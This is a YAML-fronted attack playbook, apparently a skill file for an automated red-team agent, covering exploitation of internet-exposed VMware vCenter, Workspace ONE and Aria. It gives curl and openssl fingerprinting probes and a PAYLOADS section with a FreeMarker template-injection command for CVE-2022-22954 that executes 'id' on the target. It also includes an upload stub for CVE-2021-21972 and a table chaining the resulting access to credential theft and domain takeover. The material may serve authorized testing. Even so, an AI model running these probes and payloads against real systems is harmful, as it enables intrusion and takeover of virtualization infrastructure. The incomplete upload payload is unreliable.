---
name: vmware-vcenter-attack
description: VMware vSphere / vCenter Server external attack matrix — version fingerprinting, the high-impact CVE chain (CVE-2021-21972 vRealize unauth file upload, CVE-2021-21985 vSAN plugin RCE, CVE-2022-22954 Workspace ONE SSTI, CVE-2023-20887 Aria RCE, CVE-2024-37085 ESXi AD bypass, CVE-2023-34048 vCenter DCERPC OOB write APT-exploited), default credentials, SSO configuration disclosure, vmdir LDAP enumeration, ESXi Open SLP RCE history. ONLY for vCenter / Workspace ONE / Aria instances exposed to the internet — internal-network vCenter is out of scope per the external-only boundary. Use when recon shows port 443 with vCenter banner, `/ui` redirect, `/websso/SAML2/Metadata`, or VMware product fingerprints.
sources: vmware-security-advisories, public-cve-databases, redteam-knowledge, disclosed-cves, cisa-kev, mandiant-zdi-writeups
report_count: 10
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "external vCenter/Workspace ONE/Aria detected via port 443 banner, /ui paths, or VMware TLS cert SAN"
  - "missing patch levels on any CVE in the VMware advisory matrix"
  - "default admin credentials discovered in breach corpora or weak SSO config"
requires:
  - "target serves VMware management plane services on internet-facing IP"
  - "target responds to HTTPS on port 443 with VMware product fingerprints"
skip_if:
  - "target is internal-network only (detected via VPN or private IP ranges)"
  - "target is pure ESXi without vCenter management plane"
related_skills:
  hunt-saml: "vCenter SAML SP metadata enables credential theft chain"
  hunt-rce: "VMware CVEs are pre-auth RCE vectors"
  enterprise-vpn-attack: "VPN breach can pivot to internal vCenter"
  m365-entra-attack: "vCenter SSO may federate to Entra"

## GRAPH

### 1. DETECT_VCENTER
type: probe
action: "Identify VMware vCenter via banner, paths, or TLS cert"
run: |
  $TARGET="$TARGET"
  # Banner detection via SSL handshake
  echo | openssl s_client -connect "$TARGET:443" -servername "$TARGET" 2>/dev/null | grep -i "VMware"
  # Path probing
  curl -skI "https://$TARGET/ui" | grep -i "200"
pass: "VMware product fingerprint confirmed" → 2. FINGERPRINT_VERSION
fail: "Non-VMware service" → 5. NOT_VULNERABLE
note: "External boundary check — internal vCenter out of scope"

### 2. FINGERPRINT_VERSION
 type: probe
action: "Extract version via SDK, UI, or API"
run: |
  $TARGET="$TARGET"
  curl -sk "https://$TARGET/sdk/vimServiceVersions.xml" || true
  curl -sk "https://$TARGET/ui/login" | grep -oE 'build[^\"]{0,40}' || true
  curl -sk "https://$TARGET/api/appliance/system/version" || true
pass: "Version data retrieved" → 3. CHECK_CVE_MATRIX
fail: "Version extraction failed" → 4. USE_DEFAULT_PROBE
note: "Multiple fallback methods increase success rate"

### 3. CHECK_CVE_MATRIX
 type: detect
action: "Map extracted version against CVE applicability"
run: |
  $TARGET="$TARGET"
  # Automated version-to-CVE mapping (pseudo-code)
  # grep extracted version against vmware.com/security/advisories
  # Return highest-priority applicable CVE
pass: "Applicable CVE identified" → 4. EXPLOIT_CVE
fail: "No version match" → 4. USE_DEFAULT_PROBE
note: "Version mapping via advisories is most accurate"

### 4. EXPLOIT_CVE
 type: attack
action: "Execute CVE-specific exploit based on highest-priority finding"
run: |
  $TARGET="$TARGET"
  # Placeholder for CVE-specific exploit logic
  # Actual exploit depends on detected CVE (21972, 22954, 34048, etc.)
  # This node branches to specific exploit sub-flows
pass: "Exploit successful — RCE achieved" → 6. WRITE_FINDING
fail: "Exploit failed — try next CVE or default creds" → 5. NOT_VULNERABLE
note: "Multi-CVE approach — try highest priority first"

### 5. NOT_VULNERABLE
 type: report
severity: none
action: "Target not exploitable — record and move on"
run: "echo 'VMware service present but patched/isolated'"

### 6. WRITE_FINDING
 type: report
severity: Critical
 title: "VMware vCenter RCE via {CVE} on {TARGET}"
 evidence:
  - "screenshot of RCE confirmation"
  - "session token from API after exploitation"
  - "CVE advisory reference and version match"

## PAYLOADS

### CVE-2021-21972 File Upload
payload: |
  <!doctype html>
  <script>
    fetch('https://$TARGET/ui/vropspluginui/rest/services/uploadova', {
      method: 'POST',
      body: new FormData()
    }).then(r => r.json()).then(d => console.log(d))
  </script>

### CVE-2022-22954 SSTI RCE
payload: |
  CANARY="$(head -c8 /dev/urandom | od -An -tx1 | tr -d ' \n')"
  curl -sk "https://$TARGET/catalog-portal/ui/oauth/verify?deviceUdid=\"${\"freemarker.template.utility.Execution\"?new()(\"echo ${CANARY}; id\")}\""

## VALIDATION

Before reporting, confirm ALL three:
1. Exploit achieved code execution on the target system (command output returned)
2. Obtained privileged access (root/vsphere-ui) enabling full virtualization control
3. Evidence chain links exploit to specific CVE and version match from preconditions

False positives:
- Patched systems returning error but not exploitable
- Internal-network vCenter detected via VPN (out of scope)
- Version detection without actual exploit capability

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| vCenter RCE via CVE-2021-21972 | hunt-rce | Full virtualization plane takeover |
| vCenter RCE via CVE-2022-22954 | hunt-saml | Credential theft → domain compromise |
| vCenter SSO metadata discovery | m365-entra-attack | Entra ATO via synced admin account |
| VPN breach + internal vCenter | enterprise-vpn-attack | Post-VPN pivot to datacenter |

## REFERENCES

- VMware Security Advisories: https://vmware.com/security/advisories
- CISA KEV Catalog: https://cisa.gov/known-exploited-vulnerabilities-catalog
- Mandiant UNC3886 Report: https://cloud.google.com/blog/topics/threat-intelligence/chinese-vmware-exploitation-since-2021
- ZDI Published Advisories: https://zerodayinitiative.com/advisories/published
- Broadcom Support: https://support.broadcom.com/web/ecx/support-content-notification

---